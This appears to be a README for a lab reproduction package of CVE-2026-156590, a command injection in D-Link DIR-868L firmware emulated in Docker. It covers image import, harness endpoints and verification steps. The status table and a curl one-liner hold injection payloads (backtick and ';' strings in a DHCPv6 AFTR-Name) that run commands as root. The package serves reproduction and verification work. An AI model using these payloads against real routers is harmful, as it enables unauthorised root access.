# D-Link DIR-868L RevB 2.05B02 —— 完整固件镜像 + CVE-2026-156590 复现交付

本目录是交付根目录。包含一个原厂 rootfs 的固件拟真镜像（`role=firmware`，rootfs-userspace /
qemu-user）和 CVE-2026-156590（DHCPv6 AFTR-Name / DS-Lite 命令注入）的复现三件套（PoC / PCAP / 报告）。

- 交付契约：`MANIFEST.json`（镜像 digest、固件溯源、checks/verification、tar_sha256/tar_bytes、CVE 条目）
- 固件镜像说明：`FIRMWARE.md`（来源、rootfs 改动集、仿真方式、已知偏差、验证方式）
- 漏洞报告：`REPORT-CVE-2026-156590.md`
- PoC：`poc/cve-2026-156590.py`
- 证据：`evidence/CVE-2026-156590.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 文档：`docs/`

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156590 | PASS | 208 | evidence/CVE-2026-156590.pcap | poc/cve-2026-156590.py | REPORT-CVE-2026-156590.md | CVE-2026-156590 reproduced on D-Link DIR-868L 2.05B02 firmware image: DHCPv6 option-64 AFTR-Name evil`id > /var/tmp/pwn_RV-3263707351cb125da36fd70a; echo HITRV-3263707351cb125da36fd70a` delivered via the vendor dhcp6c callback (phpsh -> inet6_dhcpc_helper.php) created /var/tmp/pwn_RV-3263707351cb125da36fd70a with uid=0; control with the same value through xmldbc without phpsh stored it verbatim and did not execute; ';' AFTR 2001:db8::1;id > /var/tmp/pwn_ds_RV-3263707351cb125da36fd70a;echo injected into the IPV4.DSLITE.php generated 'ip -6 tunnel add ... remote ...;id > ...' statement and created /var/tmp/pwn_ds_RV-3263707351cb125da36fd70a with uid=0 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['images'][0];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':2.05b02$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 digest
```

## 启动与访问

```bash
docker run -dP --name dir868l-cve "$IMG"
docker port dir868l-cve 80/tcp        # -P 每次重新分配宿主端口，务必现查
PORT=$(docker port dir868l-cve 80/tcp | head -1 | sed 's/.*://')
```

启动后 `docker logs dir868l-cve` 应看到：

```
==== DIR-868L RevB 2.05B02 boot ... ====
image_sign: wrgac02_dlink.2013gui_dir868lb
firmware  : 2.05b02 build gbbf Fri 11 Nov 2016
starting: /usr/sbin/xmldb -d -n wrgac02_dlink.2013gui_dir868lb
xmldb unix socket ready: /var/run/xmldb_sock
runtime tree: uid=WAN-2 mode=dslite
starting: busybox httpd -f -p 80 -h /emu/www
```

harness 端点（不是原厂 Web UI；见 `FIRMWARE.md`）：

| 端点 | 作用 |
|---|---|
| `GET /cgi-bin/status` | 诊断：image_sign / firmware / runtime 节点 / `/var/tmp/pwn*` 列表 |
| `POST /cgi-bin/aftr` | body=base64(AFTR Name)：按原厂 dhcp6c 回调脚本格式投递 DHCPv6 option 64 值并运行它（漏洞路径） |
| `POST /cgi-bin/helper-store` | body=base64(AFTR Name)：只经原厂 `xmldbc -P inet6_dhcpc_helper.php` 落库（对照） |
| `POST /cgi-bin/dslite` | 运行原厂 `phpsh IPV4.DSLITE.php ACTION=DSLITE_START ...`（DS-Lite start 路径） |

一键验证（对照应无 marker；触发应出现 uid=0 marker）：

```bash
curl --noproxy '*' "http://127.0.0.1:$PORT/cgi-bin/status"; echo
# 对照：良性 AFTR 192.0.2.1
printf 'MTkyLjAuMi4x' | curl --noproxy '*' -X POST --data-binary @- "http://127.0.0.1:$PORT/cgi-bin/aftr"
# 触发：反引号 payload（经 dhcp6c 回调 → phpsh）
printf '%s' 'evil`id > /var/tmp/pwn_demo; echo HIT`' | base64 -w0 | \
  curl --noproxy '*' -X POST --data-binary @- "http://127.0.0.1:$PORT/cgi-bin/aftr"
```

完整复现与取证步骤见 `REPORT-CVE-2026-156590.md` §4。

## 默认凭据

- 本镜像**没有启动原厂 Web UI**，不需要/不提供 Web 登录。
- harness HTTP 服务无认证，仅用于受控实验；**严禁暴露到公网/不可信网络**。

## 已知现象

- 原厂 `ip` 等 ARM 工具在生成脚本里会执行失败（`ip: can't guess tunnel mode` 等，见 `FIRMWARE.md`
  的已知偏差），与漏洞触发无关；注入的命令在同一行的 `;` 之后仍会执行。
- 无持久化卷：`docker restart`/`docker rm` 后 `/var` 清空，状态回到初始态。

## 目录清洁与复核

交付前已运行 `clean-delivery.sh`：构建材料（`docker/`、`work/`）归档在兄弟目录
`dlink_dir-868l_2.05b02_build/`，不在交付目录内。交付目录只保留 `poc/`、`evidence/`、`docs/`、
顶层 `*.md`、已登记的 tar、`MANIFEST.json`。
